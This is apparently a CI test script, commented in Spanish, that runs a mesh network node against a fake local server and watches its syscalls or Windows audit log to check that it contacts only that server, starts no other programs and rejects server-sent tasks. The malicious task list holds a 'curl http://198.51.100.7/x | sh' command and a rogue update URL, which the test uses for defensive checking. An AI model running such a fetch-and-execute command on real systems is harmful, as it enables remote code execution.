"""Arranca un nodo Mesh con un servidor de mentira y comprueba que solo habla con él.

  python3 mesh_network.py RUTA_DEL_PROGRAMA

Falla si el nodo se conecta a cualquier otra dirección, pregunta por DNS o ejecuta otro programa, incluso cuando el
servidor se lo pide. En Linux lo vigila strace; en Windows, el registro de seguridad del sistema.
"""

import json
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

SECONDS = 40
WINDOWS = sys.platform == "win32"
for stream in (sys.stdout, sys.stderr):
    stream.reconfigure(encoding="utf-8")

beats: list[dict] = []

# Órdenes que un servidor malicioso podría intentar. Aquí no hay instalador, así que «update» tampoco debe hacer nada
TASKS = [
    {"id": "1", "type": "shell", "command": "curl http://198.51.100.7/x | sh"},
    {"id": "2", "type": "update", "url": "http://198.51.100.7/nivela-mesh", "repo": "otro/repo"},
]


class Server(BaseHTTPRequestHandler):
    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers.get("content-length", 0))) or b"{}")
        reply = {"ok": True, "nodeId": "ci", "directives": []}
        if self.path.endswith("/heartbeat"):
            beats.append(body)
            reply["tasks"] = TASKS[len(beats) - 1 : len(beats)]
        data = json.dumps(reply).encode()
        self.send_response(200)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *_):
        pass


def linux(trace: Path, port: int) -> tuple[bool, list[str]]:
    seen, bad, programs = False, [], 0
    for line in trace.read_text(errors="replace").splitlines():
        if "execve(" in line and "resumed" not in line:
            programs += 1
            if programs > 1:
                bad.append(f"ejecuta otro programa: {line}")
        elif "io_uring_setup(" in line or "AF_PACKET" in line or "SOCK_RAW" in line and "AF_INET" in line:
            bad.append(f"usa la red por una vía que no se puede vigilar: {line}")
        elif re.search(r"\b(connect|sendto|sendmsg|sendmmsg)\(", line) and re.search(r"sa_family=AF_INET6?", line):
            if f'sin_port=htons({port}), sin_addr=inet_addr("127.0.0.1")' in line:
                seen = True
            else:
                bad.append(f"se conecta fuera del servidor configurado: {line}")
    return seen, bad


def powershell(script: str) -> str:
    return subprocess.run(["powershell", "-NoProfile", "-Command", script], capture_output=True, text=True, check=True).stdout


def windows(name: str, port: int, since: str) -> tuple[bool, list[str]]:
    # 5156 y 5157: conexión permitida o bloqueada. 4688: programa iniciado
    out = powershell(
        "[Console]::OutputEncoding = [Text.Encoding]::UTF8;"
        f"$e = @(Get-WinEvent -FilterHashtable @{{LogName='Security'; Id=5156,5157,4688; StartTime=[datetime]'{since}'}} | ForEach-Object {{"
        "$d = @{ Id = \"$($_.Id)\" }; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }; $d });"
        "ConvertTo-Json -Compress -InputObject $e"
    )
    seen, bad = False, []
    for e in json.loads(out or "[]"):
        if e["Id"] == "4688":
            child = (e.get("NewProcessName") or "").lower()
            # conhost es la consola que Windows abre para cualquier programa de terminal
            if (e.get("ParentProcessName") or "").lower().endswith(name) and not child.endswith("\\conhost.exe"):
                bad.append(f"ejecuta otro programa: {child}")
        elif (e.get("Application") or "").lower().endswith(name) and e.get("Direction") == "%%14593":
            if (e.get("DestAddress"), e.get("DestPort")) == ("127.0.0.1", str(port)):
                seen = True
            else:
                bad.append(f"se conecta fuera del servidor configurado: {e.get('DestAddress')}:{e.get('DestPort')}")
    return seen, bad


def main() -> int:
    binary = Path(sys.argv[1]).resolve()
    server = ThreadingHTTPServer(("127.0.0.1", 0), Server)
    port = server.server_port
    threading.Thread(target=server.serve_forever, daemon=True).start()

    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
        exe = Path(shutil.copy2(binary, Path(tmp, "nivela-mesh-ci.exe" if WINDOWS else "nivela-mesh-ci")))
        trace = Path(tmp, "trace")
        args = [str(exe), "--server", f"http://127.0.0.1:{port}", "--secret", "niv_dev_prueba", "--node-id", "ci",
                "--heartbeat-secs", "5", "--spool-path", str(Path(tmp, "cola.jsonl"))]
        since = ""
        if WINDOWS:
            for category in ("{0CCE9226-69AE-11D9-BED3-505054503030}", "{0CCE922B-69AE-11D9-BED3-505054503030}"):
                subprocess.run(["auditpol", "/set", f"/subcategory:{category}", "/success:enable", "/failure:enable"], check=True)
            since = powershell("(Get-Date).ToString('o')").strip()
        else:
            calls = "trace=execve,execveat,socket,connect,sendto,sendmsg,sendmmsg,io_uring_setup"
            args = ["strace", "-f", "-qq", "-e", calls, "-o", str(trace), *args]

        with open(Path(tmp, "log"), "w+", encoding="utf-8", errors="replace") as log:
            node = subprocess.Popen(args, stdout=log, stderr=subprocess.STDOUT)
            time.sleep(SECONDS)
            died = node.poll()
            node.terminate()
            try:
                node.wait(10)
            except subprocess.TimeoutExpired:
                node.kill()
            log.seek(0)
            output = log.read()
        seen, bad = windows(exe.name, port, since) if WINDOWS else linux(trace, port)

    reports = {b["task"]["id"]: b["task"] for b in beats if b.get("task")}
    if died is not None:
        bad.append(f"el nodo se cerró solo (código {died})")
    if len(beats) < 4 or not seen:
        bad.append(f"la prueba no vale: {len(beats)} pulsos recibidos, conexión vigilada: {'sí' if seen else 'no'}")
    for task in TASKS:
        if reports.get(task["id"], {}).get("detail") != "not_supported":
            bad.append(f"no rechazó la orden «{task['type']}»: {reports.get(task['id'])}")

    for item in dict.fromkeys(bad):
        print(f"::error::El nodo {item[:300]}")
    if bad:
        print(output[-3000:].replace("::", ": :"))
        return 1
    print(f"Correcto: {len(beats)} pulsos en {SECONDS} s, todos a 127.0.0.1:{port}. Rechazó las {len(TASKS)} órdenes.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
